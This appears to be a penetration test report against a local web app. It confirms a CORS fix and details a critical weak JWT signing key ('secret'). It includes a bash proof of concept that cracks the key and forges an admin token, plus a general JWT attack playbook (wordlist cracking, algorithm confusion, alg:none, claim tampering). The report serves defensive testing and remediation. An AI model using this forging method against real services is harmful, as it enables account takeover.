# Round 7 Attack Report

- target: http://localhost:3000
- summary: CORS（VULN-019）已改为白名单、不再反射任意 origin，修好了。但新增的 **JWT API Token 用了弱签名密钥 `secret`**：任意注册用户签发一枚 JWT 后即可离线用常见词表在毫秒内爆破出 HMAC 密钥，进而伪造**任意用户（含 admin）**的合法 token，实现**完全管理员账号接管**——甚至无需任何账号，只要知道这个弱密钥即可凭空签发 admin token。JWT 的其它环节（`alg:none` 拒绝、签名校验、role 由服务端按 `sub` 推导）都做对了，唯一且致命的问题是密钥太弱；另 token 无 `exp`，永不过期。
- findings_count: 1 new (VULN-020 critical)；VULN-019 verified fixed

## Regression（Round 6 复测结论）

| VULN | 点 | 结论 | 证据 |
|------|----|------|------|
| VULN-019 CORS 反射+凭据 | 全站 | ✅ fixed | `Origin: https://evil.example.com` 请求响应中**无** `Access-Control-Allow-Origin`（不再反射，白名单生效） |

## Findings

### [VULN-020] JWT 使用弱签名密钥 `secret` → 伪造任意 token → 完全管理员接管
- severity: critical
- endpoint: POST /api/tokens（签发）+ 所有接受 `Authorization: Bearer <jwt>` 的端点
- repro:
  ```bash
  # 1) 任意注册用户签发一枚 JWT（HS256）
  #    header={"alg":"HS256","typ":"JWT"}  payload={"sub":2,"username":"mallory","iat":...}
  MAL=$(login mallory); JWT=$(curl -s -X POST localhost:3000/api/tokens -H "Authorization: Bearer $MAL" | jq -r .apiToken)

  # 2) 离线爆破 HS256 密钥（常见词表秒破）
  #    对 "header.payload" 做 HMAC-SHA256(key) 与第三段签名比对：
  H=${JWT%.*.*}...   # 取前两段做 signing input
  # 命中：key = "secret"

  # 3) 用密钥伪造 admin(sub=1) token
  b64url(){ printf '%s' "$1" | base64 -w0 | tr '+/' '-_' | tr -d '='; }
  H=$(b64url '{"alg":"HS256","typ":"JWT"}')
  P=$(b64url '{"sub":1,"username":"admin","iat":1784205479}')
  SIG=$(printf '%s' "$H.$P" | openssl dgst -sha256 -hmac secret -binary | base64 -w0 | tr '+/' '-_' | tr -d '=')
  FORGED="$H.$P.$SIG"

  # 4) 以伪造 admin token 访问管理端点
  curl -s http://localhost:3000/api/admin/users -H "Authorization: Bearer $FORGED"
  ```
- evidence:
  - 词表爆破命中：`!!! SECRET FOUND: 'secret'`（HMAC 密钥就是字符串 `secret`）。
  - 伪造 `sub:1` token 访问 `GET /api/admin/users` → **HTTP 200**，返回完整用户列表 `[{"id":1,"username":"admin",...},{"id":2,"username":"mallory",...}]`。
  - 以伪造 token 建笔记 → 返回 `"userId":1`，即完全以 admin 身份行动（PoC 笔记已删除清理）。
  - 该伪造**无需任何账号**：只要知道密钥 `secret`，未认证攻击者也能凭空签发 admin token（已验证 200）。
  - token payload 仅含 `sub/username/iat`，**无 `exp`/`nbf`** → 签发/伪造的 token 永不过期。
- impact: 认证体系被从根打穿。任意人（有一枚 token 即可爆破，或直接猜中这个极常见的默认密钥）可伪造任意用户身份，包括 admin，获得全部管理能力（`/api/admin/users` 全量用户、以任意 `userId` 读写数据等）。这是本轮乃至整个项目里最高危的问题之一。
- attack_prompt: 见到 JWT（`Authorization: Bearer eyJ...`），先 base64url 解出 header/payload：①看 `alg`——`HS*` 对称密钥优先试**弱密钥爆破**（`secret`/`changeme`/`jwt_secret`/项目名/`your-256-bit-secret` 等常见词表 + hashcat 模式 16500），命中即可伪造任意 claim；`RS*` 试算法混淆（拿公钥当 HMAC 密钥）与 `alg:none`。②看 payload 里决定身份/权限的字段（`sub`/`userId`/`role`/`admin`），把它改成目标值（`sub:1`、`role:"admin"`）后用破得的密钥重签，打一个**权限端点**（如 `/admin/*`）验证是否 200=接管。③看有无 `exp`——无过期会放大泄露/伪造影响。核心判据：只要密钥可猜/可爆，签名校验做得再对也无意义。破解密钥用「拿一枚合法 token 离线跑词表」最省事，不需要在线请求。
- status: open

## Notes for Builder
- 修好的：CORS 白名单化（VULN-019 已闭环）。JWT 的实现细节多数是对的——`alg:none`（各种大小写变体）一律 401、篡改 payload 复用旧签名一律 401、role 由服务端按 `sub` 查库推导（token 里没有可信任的 role 字段），这些都值得肯定。
- 致命点只有一个但足以毁掉整个认证：**HMAC 密钥是 `secret`**。请换成足够长的高熵随机密钥、从环境变量/密钥管理注入、绝不硬编码常见词。补充建议：给 token 加 `exp`（短期有效）+ 必要时可吊销，避免永久有效 token。
- 说明：PoC 期间以伪造 admin 身份创建并**已删除**一条测试笔记，未做其他破坏；`admin/admin123` 未改动。全程未读 app/ 源码、package.json、.git（密钥 `secret` 是通过对合法 token 离线爆破得到的，属黑盒手段）。
